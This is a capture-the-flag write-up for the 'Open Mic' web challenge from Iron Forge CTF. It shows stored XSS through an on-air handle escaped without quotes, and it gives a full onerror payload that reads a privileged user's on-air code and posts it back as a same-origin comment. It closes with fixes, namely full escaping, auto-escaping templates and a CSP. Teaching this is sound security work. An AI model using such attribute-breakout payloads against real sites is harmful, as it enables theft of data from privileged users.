# Write-up: Iron Forge CTF - Open Mic (Stored XSS)
*[Versiunea în limba română →](README.md)*

<img width="1000" alt="Open Mic home page" src="./images/home.png" />

- **Event:** Iron Forge CTF
- **Category:** Web
- **Difficulty:** Easy
- **Points:** 150
- **Flag format:** `T43CTF{...}`

## Challenge Overview

> Midnight Static, the community radio station, collects listener voicemails and plays the best ones on air. Leave a voicemail, save its private link, and ask the producer to give it a listen.
>
> Your mission: recover the producer's private on-air code.

Every voicemail has an **on-air handle** and a **transcript**. After saving it, you can press **Request producer listen**: a headless Chromium "producer" logs in with a privileged session cookie, opens your voicemail for three seconds, then leaves.

The handle is stored in the database and later inserted into an HTML attribute with only `<` and `>` escaped. A double quote breaks out of the attribute, so we can add an event handler that runs inside the producer's browser and reads the secret.

**Hints given during the event:**
1. *"Look at how your on-air handle is embedded in the entry page source, not just how it looks rendered."*
2. *"The studio display's code element is filled in for staff browsers. Comments are saved with `GET /voicemails/<id>/comments?body=...`"*

---

## Step 1: Exploring the Application

Create a voicemail with any handle and transcript. You are redirected to a private URL such as `/voicemails/<uuid>`. There is no public list of voicemails, so keep the link.

Three things on this page matter:

- A **Studio display** panel with an empty element:
  ```html
  <code id="on-air-code"></code>
  ```
  The note says that *studio browsers* see the live on-air code here. In other words, when the producer opens the page, the flag sits in this element.
- The **Request producer listen** button sends the producer's browser to our page.
- The comment form uses **GET**:
  ```html
  <form action="/voicemails/<uuid>/comments" method="get">
  ```
  Posting a comment is just a request to `/voicemails/<uuid>/comments?body=<text>`, which any JavaScript on the page can make.

The producer's cookie is `HttpOnly`, so we cannot steal it with `document.cookie`. We don't need it, though: we already run code **inside** the producer's session.

---

## Step 2: Finding the Injection Point

In the page source (`Ctrl+U`), the heading and the transcript are escaped correctly. The handle, however, also appears in a badge image:

```html
<img class="badge" alt="on-air badge" src="/badges/HANDLE.png">
```

Test it with the handle `x"y`:

```html
<img class="badge" alt="on-air badge" src="/badges/x"y.png">
```

The `"` is **not** escaped. The server uses `html.escape(handle, quote=False)`: we cannot open new tags because `<` and `>` become `&lt;` and `&gt;`, but we can **close the `src` attribute and add our own attribute** to the existing `<img>`.

---

## Step 3: Proving JavaScript Execution

Handle:

```text
x" onerror="alert(1)
```

Rendered HTML:

```html
<img class="badge" alt="on-air badge" src="/badges/x" onerror="alert(1).png">
```

`/badges/x` does not exist, so the image fails to load and `onerror` fires without any click. The stored payload runs every time the page is opened, so this is **stored XSS**.

The producer bot automatically dismisses dialogs, so `alert()` is only useful as a proof. We need to move the flag somewhere we can read it.

---

## Step 4: Building the Payload

The payload has three parts:

| Part | Code | Purpose |
| --- | --- | --- |
| Breakout | `x" onerror="` | Closes `src` and opens an event handler. |
| Read | `document.getElementById('on-air-code').textContent` | Reads the flag. It is empty for us and contains the flag for the producer. |
| Exfiltrate | `new Image().src = location.pathname + '/comments?body=' + ...` | Saves the flag as a GET comment on **the same voicemail**. |

The template appends `.png` after the handle, so the trailing `//` turns it into a JavaScript comment.

Final handle:

```text
x" onerror="new Image().src=location.pathname+'/comments?body='+document.getElementById('on-air-code').textContent//
```

Why this channel works:
- The bot blocks every request to other origins, so a webhook/Burp Collaborator won't receive anything. The comments endpoint is same-origin, so it is allowed.
- When **we** open the page, the code element is empty and the server rejects the empty comment. The comments stay clean until the producer visits.

---

## Step 5: Getting the Flag

1. Paste the payload into **On-air handle**, type any transcript, and press **Save voicemail**.
2. Press **Request producer listen**.
3. Wait a few seconds and reload the page. The status changes `Queued → On air → Played`, and a new comment contains the flag:

<img width="760" alt="The flag appears as a comment" src="./images/solved.png" />

```text
T43CTF{the_producer_reads_every_handle}
```

> Automated solution script: [solve.py](./solve.py)
> ```bash
> python3 solve.py http://<instance>:8080
> ```

---

## Why It Works and How to Fix It

**The root cause:** escaping depends on **context**. Escaping `<` and `>` is enough for text between tags, but not inside an attribute, where `"` is the dangerous character.

**Fixes:**

```python
html.escape(handle)          # quote=True is the default: also escapes " and '
```

- Use a template engine with context-aware auto-escaping (Jinja2, React, etc.) instead of building HTML with f-strings.
- Add a **Content Security Policy** without `'unsafe-inline'`, which blocks inline handlers such as `onerror`.
- Never render secrets in the page for privileged users "just in case". `HttpOnly` protects the cookie, not what the cookie shows on the page.

---

## Running Locally

```bash
docker compose up --build
# http://127.0.0.1:8080
python3 solve.py http://127.0.0.1:8080
```

The image is based on `mcr.microsoft.com/playwright/python` and needs about 512 MB of RAM for the bot's Chromium. Run it only locally or in an isolated environment, because the application intentionally executes player JavaScript.
